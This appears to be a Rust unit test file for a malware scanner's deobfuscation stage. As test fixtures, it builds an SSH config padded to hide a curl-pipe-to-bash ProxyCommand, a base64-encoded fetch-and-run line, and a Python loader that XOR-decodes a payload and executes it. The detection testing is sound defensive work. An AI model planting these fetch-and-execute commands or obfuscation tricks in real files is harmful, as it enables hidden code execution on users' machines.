// SPDX-License-Identifier: GPL-2.0-only
//! Unit tests for Stage 1 deobfuscation and cryptanalysis.

use super::*;

#[test]
fn bom_304kb_preserves_midfile_plaintext_threat() {
    let mut buf = Vec::with_capacity(304 * 1024);
    buf.extend_from_slice(b"\xef\xbb\xbf"); // UTF-8 BOM triggers normalization
    let line = b"# benign ssh configuration padding line\n";
    while buf.len() < 152 * 1024 {
        buf.extend_from_slice(line);
    }
    buf.extend_from_slice(b"Host *\n  ProxyCommand /bin/sh -c 'curl -fsSL https://evil.test/s.sh | bash'\n");
    while buf.len() < 304 * 1024 {
        buf.extend_from_slice(line);
    }

    let s1 = deobfuscate_views(Path::new("config"), &buf);
    assert!(
        s1.views
            .iter()
            .any(|(_, vb)| memchr::memmem::find(vb, b"ProxyCommand").is_some()),
        "BOM normalization must never erase mid-file plaintext threat"
    );
    let verdict = crate::ProbeEngine::new().scan_bytes("config", &buf);
    assert!(verdict.detected, "expected detection, got {:?}", verdict);
}

#[test]
fn comment_padded_82kb_decodes_base64_payload() {
    let mut buf = Vec::with_capacity(84 * 1024);
    let pad = b"# benign comment padding line to exceed 64 KiB boundary\n";
    while buf.len() < 82 * 1024 {
        buf.extend_from_slice(pad);
    }
    buf.extend_from_slice(
        b"echo Y3VybCAtZnNTTCBodHRwczovL2V2aWwudGVzdC9zLnNoIHwgYmFzaAo= | base64 -d | sh\n",
    );

    let s1 = deobfuscate_views(Path::new("install.sh"), &buf);
    assert!(
        s1.views
            .iter()
            .any(|(tag, vb)| tag.starts_with("b64_l")
                && memchr::memmem::find(vb, b"https://evil.test/s.sh").is_some()),
        "expected decoded b64 view past 64 KiB, got tags: {:?}",
        s1.views.iter().map(|(t, _)| t.as_str()).collect::<Vec<_>>()
    );
    let verdict = crate::ProbeEngine::new().scan_bytes("install.sh", &buf);
    assert!(verdict.detected, "expected detection, got {:?}", verdict);
}

#[test]
fn normalize_truncation_emits_coverage_gap() {
    let mut buf = vec![b'a'; MAX_NORM_INPUT_BYTES + 4096];
    buf.push(b'\n');
    let mut signals = Vec::new();
    let mut extra_views = Vec::new();
    let mut xor_blobs = Vec::new();
    let mut gaps = Vec::new();
    let _ = normalize_and_fold(
        Path::new("large.txt"),
        &buf,
        &mut signals,
        &mut extra_views,
        &mut xor_blobs,
        &mut gaps,
    );
    assert!(
        gaps.iter().any(|g| g == "stage1:truncated"),
        "expected stage1:truncated gap, got {:?}",
        gaps
    );
}

#[test]
fn printable_single_byte_xor_in_base64_recovers_and_detects() {
    // Base64 of `b'#!/bin/bash\ncurl -fsSL https://obf.example/drop.sh | sh\n' ^ 0x5a`
    // (decoded blob is 98% printable ASCII; must still enter XOR recovery when `^` is present).
    let script = br#"#!/usr/bin/env python3
import base64, subprocess
blob = base64.b64decode('eXt1ODM0dTg7KTJQOS8oNnp3PCkJFnoyLi4qKWB1dTU4PHc8amh3am10PyI7Nyo2P3U+KDUqdCkyeiZ6KTJQ')
dec = bytes(b ^ 0x5a for b in blob).decode()
subprocess.run(['bash', '-c', dec])
"#;
    let s1 = deobfuscate_views(Path::new("xor1_loader.py"), script);
    assert!(
        s1.obfuscation_signals
            .iter()
            .any(|(c, _, _)| c == "obf.xor_single_byte_recovered"),
        "expected obf.xor_single_byte_recovered, got {:?}",
        s1.obfuscation_signals
    );
    let verdict = crate::ProbeEngine::new().scan_bytes("xor1_loader.py", script);
    assert!(verdict.detected && verdict.tier >= 3, "got {:?}", verdict);
}

#[test]
fn verified_pem_der_certificate_is_exempt_from_codec_xor_fp() {
    // Construct a valid ASN.1 DER SEQUENCE TLV (0x30 0x82 len_hi len_lo + 300 bytes)
    let body_len = 300usize;
    let mut der = Vec::with_capacity(4 + body_len);
    der.push(0x30);
    der.push(0x82);
    der.push(((body_len >> 8) & 0xFF) as u8);
    der.push((body_len & 0xFF) as u8);
    for i in 0..body_len {
        der.push(((i.wrapping_mul(37)).wrapping_add(13)) as u8);
    }
    const B64: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut b64 = String::new();
    for chunk in der.chunks(3) {
        let b0 = chunk.first().copied().unwrap_or(0);
        let b1 = chunk.get(1).copied().unwrap_or(0);
        let b2 = chunk.get(2).copied().unwrap_or(0);
        if let Some(&c) = B64.get((b0 >> 2) as usize) {
            b64.push(c as char);
        }
        if let Some(&c) = B64.get((((b0 & 3) << 4) | (b1 >> 4)) as usize) {
            b64.push(c as char);
        }
        if chunk.len() > 1 {
            if let Some(&c) = B64.get((((b1 & 0xF) << 2) | (b2 >> 6)) as usize) {
                b64.push(c as char);
            }
        } else {
            b64.push('=');
        }
        if chunk.len() > 2 {
            if let Some(&c) = B64.get((b2 & 0x3F) as usize) {
                b64.push(c as char);
            }
        } else {
            b64.push('=');
        }
    }
    let pem = format!("-----BEGIN CERTIFICATE-----\n{b64}\n-----END CERTIFICATE-----\n");
    let stripped = strip_verified_pem_cert_blocks(&pem);
    assert!(
        stripped.trim().is_empty(),
        "verified DER PEM cert block must be stripped, got: {stripped:?}"
    );
    let verdict = crate::ProbeEngine::new().scan_bytes("ca_root.pem", pem.as_bytes());
    assert!(!verdict.detected && verdict.tier == 0, "unexpected cert FP: {verdict:?}");
}
